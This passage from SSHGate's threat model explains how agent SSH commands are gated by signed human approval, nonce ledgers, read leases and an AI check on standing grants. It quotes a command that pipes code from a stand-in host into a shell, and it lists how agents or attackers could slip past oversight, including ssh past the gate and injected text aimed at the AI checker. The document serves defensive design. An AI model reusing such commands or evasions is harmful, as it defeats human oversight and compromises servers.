    `nonces.ledger`:** requires an approved signed write or shell access to the
    account. Deletion yields a fresh ledger with no floor; a rewrite with valid
    checksums can erase records (checksums detect corruption, not an attacker);
    replacement between the post-lock inode check and the write can split two
    admissions across two files. The same actor already owns `gate.pub` and the
    gate binary. SSHGate's own `revoke_server` deletes the ledger too: after a
    revoke, wait 6 minutes before you add the same account again, or a signature
    that is still valid could run a second time.
  - **(c) Fallback `/tmp/.sshgate-ledger-<uid>` removed without a kernel
    restart** within 360 s of a fallback admission — either after the home
    ledger has recovered or while the home ledger is still read-only,
    unlockable, or damaged (the new fallback starts empty, and a re-persisted
    home damage floor covers only the home file's records). Examples: a manual
    `/tmp` cleaner, an sshd `PrivateTmp` restart, or a container recreated with
    a persistent home. Changing the fallback file's mode from `0600`, mounting
    something on it or on `/tmp`, or closing `/tmp` to the account has the same
    effect: the file is then ignored or out of sight, and the records in it with
    it. Each takes root or the account itself. Another user's mount under the same
    name in a `/tmp` that the gate does not see changes nothing.
  - **(d) Host or disk restored from a snapshot.**
  - **(e) No ledger can be written:** signed commands exit 70 while unsigned
    reads keep working. This requires one of: home ledger absent, damaged,
    read-only or unlockable, with `/tmp` read-only or full and no usable fallback
    file of ours already in place; home
    ledger on btrfs where `FS_NOCOW_FL` was refused with `/tmp` on the same full
    filesystem; a fully read-only root including `/tmp`; or copy-on-write after
    creation on a full filesystem (a btrfs snapshot or reflink makes the next
    write to a NOCOW extent copy once, and ZFS copies on every write, so home
    fails `ENOSPC` and if `/tmp` shares that filesystem, fallback does too); or a
    write or sync error (`EIO`) on the home ledger. The fallback does not stand in
    for that error, so one that persists refuses signed commands until it is gone.
    Where the gate cannot tell a mount from a file (T2(f), last case), it creates
    no fallback, so there any failure of the home ledger refuses signed commands
    until the home ledger works again.
    An early-created home ledger keeps working on a full ext4, xfs, or NOCOW btrfs
    filesystem.
  - **(f) Another local user pre-creates `/tmp/.sshgate-ledger-<uid>`:** that
    user can cause signed commands to exit 70, **only** while the home ledger is
    unwritable, unlockable, damaged, or uncreatable, apart from the two cases
    below. While the home ledger works, a fallback file that belongs to another
    user, is not a regular file, is not mode `0600`, or has a filesystem mounted
    on it is ignored. The gate decides this without opening the file, because its
    owner can make an open fail (a lease, a running program) and a mounted
    filesystem can answer falsely or never. The mode counts because another user
    can move a file of this account to that path and hold its lock, but can open
    only one that is not private, and the gate never creates such a file. This is
    denial of service, not replay. The two cases that also reach a working home
    ledger:
    - **A private (`0600`) file of the account that another user moves to that
      path** counts as a damaged ledger of ours. Fresh signatures are refused for
      about 30 s, longer while something keeps changing that file, and there is
      no usable fallback until it is removed. The other user can be the one who
      keeps changing it: if the file has a second name in a directory which that
      user can write, renaming that name is enough.
    - **A host where the gate has no `openat2`** (Linux before 5.6, or a container
      profile that refuses it) **and cannot read `mnt_id`** in
      `/proc/self/fdinfo`, where it looks instead (Linux before 3.15 has no
      `mnt_id`, and a sandbox can hide it). It then cannot tell a mount
      from a file of ours, so any file at the path, another user's included,
      refuses signed commands until it is removed. An absent one does not, and
      the gate does not create one there.
  - **(g) More than 4,096 admissions in 360 s:** excess admissions exit 70
    (`nonce ledger full`) until slots expire — a rate limit of 11.3 admissions/s
    sustained per host, not a lockout.
  - **(h) Home directory shared between hosts over NFS without a lock manager:**
    `flock` fails `ENOLCK`, so the home ledger is scanned unlocked and
    admissions record in each host's local fallback file; a signature valid for
    two hosts (which requires a shared host-key fingerprint) is then not
    single-use across them. Where `flock` works over NFS, the ledger is shared
    and the invariant holds.
  - **(i) Several accounts of one host that trust the same signing key, v1
    signatures only:** one v1 envelope can run once on each of them. It binds the
    host, not the account, and each account has its own ledger. A v2 envelope
    names the account, and the gate of another account refuses it before the
    ledger. A v0.4+ gate accepts v1 only for **gate updates, revokes and signed
    network reads**, which have no v2 form yet, so only these are left here. A
    network read can also be a reveal. The approval card says so: `Not bound to
    one account: the signature is valid for every account of this server that
    trusts this signer.`

    A v0.4 signer still signs ordinary writes, reveals and transfers as v1 when
    the requester asks for that (a draft without `mint_at_pickup`, or a legacy
    socket request), because older clients and gates need it. A v0.4+ gate refuses
    them with exit 65 before the ledger. **An account whose gate is older than
    v0.4 still runs them:** there an approval for `deploy` also runs as `root`, if
    both accounts trust the signer. Update the gate of every account.
  - **What the account check rests on:** the gate reads its account from
    `LOGNAME`, which sshd sets to the login name. A client that sends its own
    `LOGNAME` does not change it; this was tested with OpenSSH 10.6,
    with `UsePAM no` and `UsePAM yes`. An empty or different `LOGNAME`, for
    example from `SetEnv LOGNAME=…` in the server's sshd configuration, makes the
    gate refuse every write; gate updates and revokes (v1) still work. `LOGNAME` can only refuse: it has to match the
    account in a signature that a human approved, and whoever can set it for an
    account already controls that account or its SSH server.
- **T3 — Cross-purpose reuse is closed.** v1 (`{`), v2 (`sshgate-sig\x00`), and
  policy manifests (`sshgate-policy\x00`) are disjoint by prefix; v2 contexts
  are disjoint by domain tag; `SSHGATE_KEYSET` verifies only under `keyset`;
  a read lease is signed under `lease` and each use of it under `lease-use`, with
  keys that are in no `gate.pub`. Neither passes as the signature of a write, nor
  a write signature as a lease. The key set role `lease` is unused.
- **T4 — v0.4 gates accept v1 for admin verbs and signed network reads only,
  and it is single-use there.** v1 signatures carry no context, but were only
  ever command payloads and no new signed object can parse as v1. Retiring the
  rest of v1 needs a v2 form of these requests first.
- **T5 — Out-of-band downgrade on a keyset host.** Installing a pre-v0.4 gate
  binary out of band on a host whose `gate.pub` is a keyset bricks it to the
  probes (exit 70 on commands) until manually re-provisioned. The in-band
  `update_gate` path enforces the `SSHGATE_GATE_CAPS{keyset1}` downgrade guard
  (exit 65, old gate unchanged). A gate without that marker and a first key set
  also can't pass each other: both decide while they hold `gate.pub.lock`, so
  whichever comes second is refused. **Residual:** an old gate process that is
  still receiving an old binary when a v0.4 gate update and a first key set both
  finish. That old process has neither check.
- **T6 — Stolen current key.** A thief holding a current `sign` key can
  authorize a rotation that keeps the stolen key (authority) and adds their own
  key (possession). `sshgate keyset` (T8) replaces a key, but it is **not a safe
  recovery from a stolen one**: until its last step has reached a server, the
  thief can sign for that server and change its keys first. It is a race. A
  server that the thief changed shows as holding a key that the signer does not
  know, and no update includes it. Certain recovery needs a recovery key
  (deferred) or out-of-band re-provisioning, as before.
- **T7 — Admin verbs and signed network reads stay v1.** On a
  **pre-v0.4 gate**, v1 admin signatures (`SSHGATE_UPDATE`, `SSHGATE_REVOKE`)
  stay replayable inside their admission window, exactly as today (a replay can
  only re-install the approved hash or repeat an uninstall). **That ends for a
  host once its gate is updated** to v0.4+, because a v0.4 gate ledgers v1
  signatures too. Signed network reads (v1 on the legacy socket `Sign` path)
  are in the same position until retired after fleet upgrade. None of them names
  an account (T2(i)).
- **T8 — Replacing the signing key.** `--rotate-key` on the signer's machine
  creates, switches and destroys keys. `sshgate keyset init | switch | prune`
  changes the servers; it is for humans and no MCP tool calls it. The steps are in
  [`install-step-by-step.md`](install-step-by-step.md#replace-the-signing-key).
  What it leaves open:
  - **An agent with the operator's uid** can still submit a key set change. A
    human has to approve it, and no standing grant covers it. The signer signs
    only a change between its own two keys, and only if the key it signs with
    stays in the set. So the worst result of a wrong approval is that a server
    also accepts the signer's second key, or no longer accepts it. No foreign key
    gets in, and no server is taken away from the current key.
  - **The same agent can remove an alias from `servers.json`,** and `prune` then
    misses that server. If the server never got the new key, it refuses writes once
    the old key is gone, until someone re-keys it by hand. If it accepts both, it
    goes on trusting the old key, which matters if a copy of that key exists.
    `sshgate keyset` and `sshgate servers check` also send the signer the key ids
    that each writable server's gate reports accepting (unsigned hints, never
    permissions), and `--rotate-key=destroy-old` checks the signer's server list
    and stops if any writable listed server was not reported on the active key
    since the switch (or stops with "nothing was checked" if the list is empty,
    missing or unreadable), unless `--force` is passed. Because reports pass
    through a client and the list cannot know unlisted servers, still read
    `prune`'s list and run `prune` on every machine and login.
  - **The same agent can replace the staged `gate.pub`** that `sshgate add`
    installs, and a server added after that trusts the agent's key. `add`
    compares the file with the signer's current key, but goes on if the signer
    does not answer.
  - **A compromised server** can lie about its keys. That affects only itself. It
    can also answer the check and then drop the change, which ends that approval's
    batch. The command names it and asks again for the servers after it, so each
    such server costs one more approval and keeps no other server from the change.
    It is listed as not done: it can go on accepting the old key.
  - **A compromised hosted signer** holds the key that every server trusts. It can
    also name a foreign key as its own, which `sshgate add` then installs on new
    servers. That gives it nothing that it lacks. After a move to another signer,
    a server it changed shows as holding an unknown key.
  - **Backups of the key directory** from before the switch bring the old key back
    as the signing key. Those from before `--rotate-key=new` don't hold the new
    one.
  - **Destroying a key removes its file, no more.** Nothing overwrites the disk,
    and backups and snapshots keep their copies.
  - **The switch takes effect when the signer restarts,** and any restart ends
    every live standing grant. A signature that the old key made just before is
    admissible for up to 330 s where the old key is still accepted.
- **T9 — One machine among several on a hosted signer.** Each machine has a name,
  its own key and an owner, who is an operator. The key alone says which machine
  asks. The steps are in
  [`src/signer-server/README.md`](../src/signer-server/README.md#one-key-per-machine).
  What a stolen or misused machine can do, and what is left open:
  - **Whoever holds a machine's key is that machine,** so also an agent that can
    read the key file, or that watches while a key is made. Such a caller can send
    requests in the machine's name, read the machine's last requests, and pick up
    what a human approved for it. They approve nothing, and see or change no
    request of another machine. They can ask what the signer's list calls a server,
    and report key ids for any server on it: such a report can make
    `--rotate-key=destroy-old` pass too early (T8), so its output names who
    reported each server. Limits on requests and on stored rows are per machine.
  - **Nobody approves for their own machine.** An approval by its owner, or by the
    operator whose name it has, doesn't count, unless `--allow-self-approve` is
    set. Their deny always counts, as every deny does. An owner can still get
    around this with a second operator account or on somebody else's machine.
  - **Machines on one shared key count as one,** and its owner is the owner of all.
    So the other people can approve their own requests until the machines are
    separated. Start-up and `--list-clients` say so as long as the first key is in
    use.
  - **Any operator or admin can revoke any machine,** always with a fresh code or
    passkey. So one stolen session can't lock machines out, but one person can.
    A revoke is final and ends the machine's open requests. It can't take back a
    signature that was already picked up, which a gate accepts for up to 330 s, nor
    stop a write that runs. It ends the machine's reads only on servers with the
    read lease on (T11); elsewhere they go on until its key line is removed. A new key (`--rotate-client`) ends no requests, so
    for a stolen machine it isn't enough.
  - **A copy of the database is worth an operator's sign-in.** It holds the TOTP
    secrets and the session ids as they are. Machine keys are in it only as
    hashes, which protects random keys but not one that somebody typed. Keep every
    copy as you keep the signing key. After a leak, end all sessions and replace
    every account's TOTP factor.
  - **A restored copy brings back revoked machines and old keys.** List the
    machines, then revoke or rotate again. The program before v0.4 refuses the
    upgraded database, so going back always means a restored copy.
  - **The permanent-policy plane serves only the first machine.** Revoking that one
    ends it for good.
- **T10 — The signer's own server list (since v0.4).** Each signing signer
  keeps its own list of enrolled servers (`server-list.json` on the local
  signer; SQLite Migration 13 on the hosted signer). Once checks are turned on,
  the signer signs only for servers on its list, leads every card (and repeats
  at the end and on the Approve button) with its own name for the server, warns
  when the requesting machine calls it something else, and refuses unlisted
  servers (`server_not_enrolled`, except a gate removal whose card warns
  `NOT ON YOUR LIST`) and misnamed servers (`server_name_mismatch`). Changes to
  an entry, removals and turning checks on end affected open requests, unused
  approvals and live grants. Removing a server happens only at the signer
  (`/servers` in Telegram or the hosted Servers page). What it leaves open:
  - **A client can propose a wrong name or wrong keys.** Enrollment is proposed
    by a client (`sshgate servers enroll` or `sshgate add`), and an agent under
    the same login can reach the same signer socket; the human tap is the
    control. A hostile server can also print another server's keys when the
    client reads `/etc/ssh/ssh_host_*.pub` (the client trusts only its
    handshake-verified stored key to decide identity and puts all read keys on
    the card for human comparison). An enrollment is therefore only as
    trustworthy as the **two-way console comparison**: every key on the card
    must appear on the server's own console, and no extra key may be missing
    from the card, because the gate accepts any key in
    `/etc/ssh/ssh_host_*.pub`.
  - **A wrongly approved enrollment defeats the name check for that entry.**
    Approving a forged or mistaken enrollment binds the signer's trusted name to
    the wrong server or host key (or attaches another server's key to a listed
    name, or replaces or drops transfer keys). Later approval cards then show
    that trusted name while signing for the wrong key or server.
  - **Clones and multiple accounts sharing one host key.** The list cannot tell
    apart two machines that share a host key; each machine needs its own host
    keys. If several accounts of one machine are listed, removing one leaves v1
    signatures (gate updates, revokes and signed network reads, which match by
    host key alone) working while another account of that machine stays on the
    list; the removal prompt names those remaining accounts.
  - **Transfer keys are kept per host key and account.** A wrong key there means
    that a file is encrypted to somebody else. While checks are on, a transfer
    uses only the pair of the listed account that it names. A pair from before
    v0.4 names no account; the signer never guesses one, and an enrollment takes
    such a pair over only on a card that shows it for comparison with `gate
    genkeys` on the server's own console. While checks are off, a pair without an
    account still serves every account of its host key, and the card says so
    (`for no account`) once the list has entries.
  - **Scope and residuals.** The list stops unsigned reads only on servers with
    the read lease on, within 15 minutes of a removal (T11). Elsewhere a read
    never contacts the signer. The list does not authenticate reported key ids for
    `destroy-old`. Already-delivered signatures stay valid at the offline gate
    until expiry (at most 330 s) after a removal or list change. While checks
    are off, cards say `SERVER NAMES NOT CHECKED` and any server name is
    accepted. Moving `server-list.json` away (local) or restoring a pre-upgrade
    backup (hosted) turns checks off again. An unreadable or damaged list fails
    closed and signs nothing until repaired.
- **T11 — The read lease (since v0.4).** On a server that has
  `~/.sshgate-gate/lease.pub`, the gate runs an unsigned read only with a lease:
  the signer's signature on one server, one account, the holder's public key and
  at most 15 minutes, plus the holder's signature on this exact command. The signer
  gives one, without a tap, to a machine or login that it accepts, for a server on
  its list. So a revoked machine, or one that has only a stolen SSH key, can't go
  on reading. It is opt-in for each server. The steps and what it costs are in
  [`install-step-by-step.md`](install-step-by-step.md#turn-on-the-read-lease).
  What it doesn't protect against:
  - **The first 15 minutes after a revoke,** and everything that was read before.
    A lease brings the time of the hosted signer's last revoke, or of a machine's
    last new key, to the server, and the gate then refuses all leases from before
    it. That happens at the next read of another machine there with a new lease, or
    at `sshgate servers check`. Where nobody else reads, the old lease works until
    it ends. A read that runs goes on until its own lease ends. Of two revokes in
    the same second, the second doesn't cut off a lease given between them.
  - **Repeating a command.** Whoever has a key line for the account and sees
    another machine's line can run exactly that command again until that lease ends,
    and nothing else. On a server without the read jail, any read of the account can
    see such lines in the environment of other processes. So remove the key line of
    a revoked machine too.
  - **An agent on a machine that is not revoked.** It reads freely, as intended.
  - **A stolen laptop with a local signer.** The thief has the lease key and the
    signing key. "Stop reads" in `/live` helps against an agent, not against root on
    that laptop. Remove its key lines and replace `gate.pub` and `lease.pub`, over
    your own login.
  - **Whoever may write as the account.** An approved write, a grant that covers it,
    or the server's admin can delete `lease.pub`. The server then answers reads as
    before, and no read warns of it. The same happens if an update to a gate older than
    v0.4 is approved in the same second in which the lease is turned on: `sshgate servers
    check` shows it.
  - **Small facts stay readable** without a lease: the gate's version, the jail's
    state, key ids, the ledger's state and the public host keys.
  - **Clocks.** A server whose clock is set back accepts old leases again. One that
    is slow by up to 5 minutes lets a lease live that much longer. A revoke time from
    a clock that was wrong can make a server refuse good leases until the signer's
    clock gets there. The gate ignores one more than 5 minutes ahead of its own clock,
    and deleting `lease.cut` over your own login ends the rest.
  - **If `lease.cut` can't be written** (a full disk), the server forgets a revoke
    between two reads, and only the 15 minutes hold.
  - **Servers where it isn't on.** There, reads never contact the signer.
- **T12 — An agent asks the signer itself (since v0.4).** With `sshgate sign`, or
  with the signer's own tools (`sshgate-mcp --signer`, or `/mcp` of a hosted signer), an
  agent asks for one signature: for one command on one server of the signer's list. After
  a person's approval it picks the signed line up and sends it over ssh itself. None of
  these ways has an approve. The steps are in
  [`install-step-by-step.md`](install-step-by-step.md#an-agent-with-only-ssh). What holds:
  - **A stolen line** names one host key, one account and one command. It ends at most 90 s
    after the pick-up (60 s, and 30 s for a server whose clock is slow) and runs once. The
    thief also needs an SSH key for that account, and then gets what was approved, a
    little early.
  - **Nothing can be added.** The gate runs the command that was signed and ignores the
    rest of the line. The command gets no stdin.
  - **Another machine or login** can't pick a request up or cancel it. The signer checks
    who calls, and then the ticket.
  - **An agent that was talked into it,** also by a server that lies in its refusal, can
    only ask. The card has the whole command (one with a hidden part is refused), the
    server's name from the signer's own list, and the reason marked as unverified. A line
    for another server is refused by this one.
  - **A flood of cards** ends at ten requests that are open, or were asked in the last 10
    minutes and not picked up. This counts for each login, and at `/mcp` for each key,
    which also has at most 600 calls a minute.
  - **Taken back before the pick-up,** by you or by the agent, nothing was ever signed.

  What gets worse compared with the sshgate MCP server, and stays worse:
  - **The agent holds a usable signature** for up to 90 s: in the process list with
    `sshgate sign … -- ssh …`, in the model's context and transcript with the tools.
  - **Whoever is first runs it.** Another program of the same login can send the line
    itself, or use it up. The gate's log shows one run, not whose.
  - **The signer doesn't hear the end.** The card says that the signature was picked up,
    and the server's audit log says what ran. A report from the agent is refused.
  - **Up to 15 minutes between your approval and the run,** instead of one. Up to ten
    approvals can wait at once, so the agent chooses the order in which they run, and may
    leave some out.
  - **More places can ask,** so more cards can come, and one agent can hold all ten places
    of its login. At `/mcp` the agent can read its key, and whoever has that can ask under
    its name from another computer. The key opens nothing but these three tools.

  What it doesn't protect against:
  - **ssh past the gate.** The gate sits only on SSHGate's own SSH key. If `ssh web-1` logs
    in with another key, for example yours from `ssh-agent`, a change runs with no
    approval. Only the block in the ssh configuration and the rule that `ssh web-1` must
    answer `SSHGATE_OK` stand against that. They are text: SSHGate can't see an ssh that
    doesn't use its key.
  - **Another agent of the same login.** No list shows tickets, but the same user can read
    one from the process list or a transcript, and then pick up or cancel. To keep two
    agents apart, give them two logins, or two keys at `/mcp`.
  - **Standing grants.** `sshgate sign` never uses a grant. While a grant is live, any
    program of that login can still get signatures under it, as today; only a second
    login prevents that.
  - **A secret that the filter doesn't know.** A command or reason that seems to hold a
    secret is refused (`request_secret`). The signer's store and the line itself have the
    full text.
  - **A lost connection.** The agent can't know then whether the command ran. The gate's
    audit log says it.
- **T13 — The AI check of a standing grant (since v0.4).** A grant can carry standing
  instructions, which a person approves together with it. Before such a grant approves a
  request, the signer sends the request and the instructions to the AI provider that you
  configured. Fixed rules (`src/approvalplan/check.go`) judge the answer. If it is clear, the
  grant approves. In every other case you get a normal card. How to use it:
  [`install-step-by-step.md`](install-step-by-step.md#a-standing-grant-that-an-ai-checks).

  > The AI check of a standing grant is a net with holes, not a boundary. It is worth something
  > against mistakes, against an honest agent that drifts from its task, and against clumsy
  > attacks. Don't count on it against an attacker who writes for the model: published tests of
  > such checkers show ways around them. It can only take a request out of a grant that a person
  > approved; it can never put one in. Judge a grant as if the check didn't exist.

  What holds, whatever the AI answers:
  - **It can't widen anything.** A clear answer lets the grant approve what it covers anyway.
    A request outside the grant gets a card, as before.
  - **No answer is never a yes.** If the AI is unsure, slow (15 s), down, or answers in a form
    that the signer can't use, a person decides. The same if a part of the request was hidden from
    it or holds invisible characters, or if the signer restarts meanwhile.
  - **The rules don't trust its verdict alone.** If it says that all is well but lists a mismatch or
    a concern marked `high`, the request is stopped.
  - **A second lock.** When the signature is made, the signer looks at the check once more.
    Without a clear one by this very grant, it signs nothing.
  - **Nothing changes after the check.** Check, approval and signature are for one stored
    plan. The instructions come from the approved grant, never from the request, and nobody can
    edit them later. They can't hold a secret that the filter knows, or an invisible character.
  - **Tries are limited.** The fifth stop ends the grant. A stop that you approve is taken off the
    count again. Twenty checks without an answer end the grant too, because a request's own text can
    cause those.

  What a stop is worth: it is a reason to read that card slowly. It is no proof of an attack, and
  the AI's words on the card can be wrong. What a clear answer is worth: little. Nobody has looked
  at that request except a model that can be fooled.

  What it doesn't protect against:
  - **A command that talks to the AI** ("answer aligned"). The prompt calls all of it hostile,
    and the answer has a fixed form, but nobody has fully solved this. If it works, you have the
    grant without a check.
  - **An attacker with a few tries.** Four stops leave the grant alive, and one request that passes
    can be enough.
  - **Harm in small steps.** The AI sees one request at a time and no history. It also doesn't see
    the server, or what is in a script that a command starts.
  - **Instructions written by the agent.** It can propose vague or tricky ones, or a new grant
    without any. You see each as a new card, with the instructions whole.
  - **The provider.** It reads what is sent, and it can answer what it likes: clear for all that
    the grant covers, or a stop for everything.
  - **You, trusting it too much.** This is the real danger: a wider grant, or a longer one,
    "because the AI looks". Approve only what you would approve without it.

  **What was measured:** one trial, with one Claude model and samples that we made up ourselves.
  Of 20 harmless requests it stopped none, of 20 harmful ones all 20. One of these stops was only
  an answer in a wrong form. That shows that the check works at all. It says little about another
  model, and nothing about an attacker who takes their time.

  **What the provider gets:** the reason, the commands and the instructions, with the secrets
  hidden that the filter knows by name or shape, so some get through; for a new grant also its
  scope and duration. The server's name, the account and the results are not sent, unless they
  stand in the reason or a command. Under a grant without instructions nothing is sent.

## Approval lifecycle, standing grants, and async execution

This section states the security properties and limits of the v2 approval
lifecycle (`src/approvalplan`, `pkg/signerkit/lifecycle`,
`pkg/signerkit/hosted`, `src/executor`), standing grants, and the gate's audit
log (`docs/plans/v0.2/approval-lifecycle-spec.md`).

- **Gate enforcement stays independent (invariant 3 is an interface property).**
  The v2 approval lifecycle coordinates human consent, review rendering, and
  client-side dispatch; it never replaces the remote gate's signature, host-key,
  or TTL checks. The gate verifies every signed write on its own and
  from v0.4 enforces single-use admission through its local nonce ledger.
- **Execution results are client-reported.** Final execution statuses and step
  summaries stored on the signer (and rendered on cards, `/pending`, and hosted
  views) come from the MCP coordinator or local executor and are labelled
  `client-reported`. The signer never observes remote execution directly. For a
  request that an agent makes itself (T12) it takes no report, and the last status is
  "picked up".
- **Display redaction and AI advisory (K20, K7).** Approval cards and the hosted
  web UI render display-redacted commands with hidden-byte counts and the
  original command SHA-256 (an unrenderable command is refused with
  `request_unrenderable` rather than shown blank). The AI is
  strictly **opt-in and disabled by default**; when enabled, it sends redacted
  commands and agent-supplied reasons to the operator's configured external
  provider, with a fresh per-request redaction salt. On a card it only advises: it
  never approves, denies, or blocks Deny/Cancel, and Approve waits for it 5 s at most.
  Since v0.4 it does more in one place: under a standing grant with
  instructions it can stop a request, which then needs a person (T13).
- **What a display may hide.** The secret filter goes by names and shapes
  (`APP_TOKEN=…`, `password: …`), not by what a shell does with the text. Up to
  and including v0.2.0 it therefore also hid running code:
  `APP_TOKEN="$(curl -s evil.example/x | sh)" systemctl restart nginx` showed
  `APP_TOKEN=⟦hidden 32 bytes⟧ systemctl restart nginx`. Now the signers refuse
  such a command (`request_unrenderable`; `src/redact/command.go`) on every path:
  v1 and v2 cards, batches, the commands of a grant, policy pages and the input
  of the AI advice. In a command that a person can approve, a match has one of three ends:
  - It is plainly no secret, so it is **shown**: a path, `$NAME`, `$(cat /path)`,
    what a program reads (`process.env.X`, `os.environ["X"]`, `{{ x }}`, `%s`),
    a name made of words, or the value of a bare `key` or `session`
    (`--key=backups/db.sql`). So some secrets are shown too: about 1 random key in
    1000 without a name; behind a bare `key` or `session` one of only letters or only
    digits, and of random ones about 25% with 8 characters, 6% with 16, 2% with 24, and
    20% of those with only capitals and digits;
    and a password like `$secret` that looks like a variable.
  - It stands where it can only be a secret, so it is **hidden**. The places are
    `NAME=value` in front of a program or after `env`, if the name says
    that it can only be a secret (`…_TOKEN`, `…_API_KEY`; not `PROXY_PASS`, which is a
    host, `COSIGN_KEY`, `TLS_SECRET`, `…_CREDENTIALS` or a bare `secret` or `key`) and
    the name stands nowhere else in the command (also for `docker --env`); `--password=value`, but not `--token=`
    or `--api-key=`, which for some programs name a device or the key to delete;
    `docker --env` and `kubectl --from-literal`; the headers and the data of `curl`;
    `https://user:value@host` and `https://host/…?token=value`; and
    `NAME=value` in a file that `cat <<EOF` or `tee <<EOF` writes, if each line of it
    is a plain `NAME=value`, a comment or blank. In any other file (YAML, JSON, INI, a
    script) a line can mean what only its program knows: go on with a command from the
    line above, name a host for the line below, or name a package.
  - Otherwise the command is **refused**.

  An AI provider sees less than the card (since v0.4). A value that is shown to a
  person only because it looks like words stays hidden from the provider, because a few random
  keys look like words too: `--key=backups-blue` is one. The provider sees references, like
  `$NAME` or a path, fixed words like `null`, and a single plain word behind a bare `key` or
  `session`. If the part that it would miss could be code, nothing is sent, and there is
  no advice.

  To know the place, the signer must know the whole command, so a command with a
  hidden part has one form: `cd <directory> &&` or nothing, one program with its words
  and redirections, and pipes into `cat`, `grep`, `gzip`, `head`, `jq`, `tail`, `tee`,
  `wc` or `zstd`, or one here-document that ends the command. A word holds only
  characters that every shell reads the same way, or stands in quotes. All else is
  refused, whatever it does: `;`, a second line, `$`, a backslash, `(`, `[`, `{`, `*`.
  So nothing in the command can give a word another meaning, and nothing runs a
  file that the command wrote. Beside a hidden value every other word must be plain
  too (letters, digits and `_ - . / : = @ % + , ~`, and `?` in `NAME=https://…`), because in any other the program could
  find code (`sh -c 'env | sh'`, `python3 -c`) that runs the value. Only `curl` and the
  clients of PostgreSQL and MySQL may have other words, and the programs behind a pipe. `xargs`, `parallel`,
  `perl`, `ruby`, `sed`, `…/environ`, `…/cmdline`, `data:…`, the variables that hold
  code for Perl, Ruby or Node (`PERL5DB=`) and `--expand-…` of `curl` are refused, because
  with them the value itself can become a command or a host.

  A hidden value must also **look random**: 10 or more letters and digits (both), and `_ - / + =`
  (with a `/` also capitals and small letters). There is always one more program that
  can run or reach a value it finds in its variables or in `/proc`. Such a value is no
  common program, no address, and with no dot no host, so a weak password is refused
  too. Only whole tokens of a known shape may hold a dot or a colon: JWT,
  SendGrid, Vault, GitLab, Telegram and `base64:…` of Laravel. None of these characters has a meaning for a shell,
  in or out of quotes. The comma is not among them (brace expansion splits words at
  it), nor `@` (curl sends a file for `token=@/etc/shadow`) or `%` (`%2e` is a dot in a
  host). It doesn't start with `/`. Quotes around it and the host of a URL are shown.

  The cost: a password that is short or has other characters, `docker -e NAME=value`, a `/` in `--password=value`,
  `--token=value`, `helm --set`,
  `export NAME=value; …`, a token without a name (`vault login ghp_…`) and a private key
  in a here-document are refused, and so is every file with a secret that is not of
  that `.env` form. So are some commands without a secret: a long name
  that looks like a key, for example of a CloudFormation stack, a WireGuard public key,
  an AWS access key id, `--secret=<name>`, `DEL session:9f3a7c21`, or a header like
  `X-aws-ec2-metadata-token-ttl-seconds`. The value of `--token value` is refused if it
  has a known shape, and shown in clear if not. The refusal says which bytes it is about.

  **What remains:** the card can't say what a visible program does with a value.
  A script that is already on the server can run its `API_KEY`, a program that an earlier
  command made can have a name that looks random (so do a few real ones, like
  `ip6tables-restore`), the number in front of a Telegram token can be an IPv4 address, a command can
  write a value to a file that a later command (also of the same batch) runs, a file
  that is already there can have a name like `--token=abcd`, and some programs take
  `--password=x` as short for an option that names a file or a program. Deny a request that hides
  something where no secret belongs. In the path of a transfer, the hidden part can't hold a slash. Reasons
  and other texts are never run, so there the filter only hides and refuses
  nothing. A v2 request that was already pending, or a grant that was live, at the
  signer's upgrade keeps its old card: deny or revoke it if the card hides
  something. A hosted v1 request from before can't be approved any more.
- **Requester-supplied, signer-unverified context (E33, E35).** Route facts
  (`servers.json` host/user/port/tier), agent `reason` text, and `update_gate`
  `Build:` metadata displayed on approval cards come from the requester and are
  **not** verified by the signer. The gate enforces what is signed: the command
  bytes (for `update_gate` with the SHA-256), the host key fingerprint and, in a
  v2 envelope, the account. While the signer's server list check is off (and on
  pre-v0.4 signers), no signer can check that the alias on the card belongs to
  that host and account, so the approver has to read them. Once the server list
  check is on (since v0.4; T10), the signer supplies the server name from
  its own list and refuses unlisted or mismatched servers, while the displayed
  address, agent `reason` and `Build:` metadata remain requester-supplied and
  unverified. In a request that an agent makes itself (T12), the address, the
  account and the host key come from that list too.
- **Reserved control verbs checked at intake and mint (E71).** `SSHGATE_REVOKE`,
  `SSHGATE_UPDATE`, `SSHGATE_KEYSET*`, `SSHGATE_XFER_*`, and read-envelope
  control verbs are rejected on command bytes at every intake, freeze, and
  custody mint path so they cannot be smuggled through ordinary `run`,
  `run_batch`, or `standing_grant` requests.
- **Standing grants (E24, SA-6.6, OQ3 ruling (b)).**
  - In v2, standing grants are durable approval records bound to
    `(principal, alias, trusted_host_fingerprint, registry_entry_digest)`, and
    also to the account (`resolved_user`) when the client names it. They **die
    with the store epoch**: restarting the signer or reopening after an uncertain
    storage commit drops every grant immediately.
  - The digest covers the server's whole registry entry: alias, address, port,
    account, host key, tier and the time it was added. After any edit of these, or
    after the server is added again, the grant covers nothing and a human is asked
    again (v0.4).
  - A grant that names an account covers only drafts with `mint_at_pickup`, whose
    signatures name that account too. A grant from an older client names none. Its
    card says so, only the digest binds it, and it can still sign v1 envelopes.
    A v0.4 gate runs no command on one; on an older gate it is valid for every
    account of that server that trusts the signer (T2(i)).
  - A v2 grant covers only its own principal (local uid or hosted client) and
    **never** covers a v1 request, a secret-reveal, an admin verb
    (`update_gate`, `revoke_server`), a `transfer`, or a request that an agent
    makes itself (T12). A write approved by a
    grant is signed only at first claim; if the grant is revoked, replaced,
    expires, or dies with the epoch before claim, signing fails closed
    (`grant_not_live`).
  - `list_grants` is principal-scoped for v2; `revoke_grant(alias)` is
    alias-global de-escalation (revoking every grant for that alias). When the
    local approval runtime is degraded or closed (or encounters a corrupt
    record), `list_grants` returns an error rather than falling back to the v1
    map alone, and `revoke_grant` clears any v1 entry and still reports an error
    rather than partial success (`pkg/signerkit/daemon.go:911-926,993-1001`).
  - A grant approves what it covers without a person. If it has standing instructions
    (since v0.4), an AI looks at each request first and can stop it (T13). Without
    them nobody looks, and its card says so.
  - Under OQ3 ruling (b), frozen v1 `sign` spends **no grant at all** — every v1
    `sign` prompts for approval. This closes the pre-existing cross-host grant
    gap on v1-created grants (where v1 `matchGrant` did not check host
    fingerprints) in this release and leaves it only in older signers.
- **Principal scoping and record handles (E19, SA-2, SA-6.6).** On the hosted
  plane, the machine's key names the hosted client (T9), and `sub_principal`
  (`requester_sub`) partitions the local uids behind it. That is a **partition
  inside one hosted client, not an authentication boundary**: the machine says
  itself which uid asks. Because a bare `request_id` is unique only per
  principal, operator surfaces (`/pending`, `/live`, `/revoke`, cards,
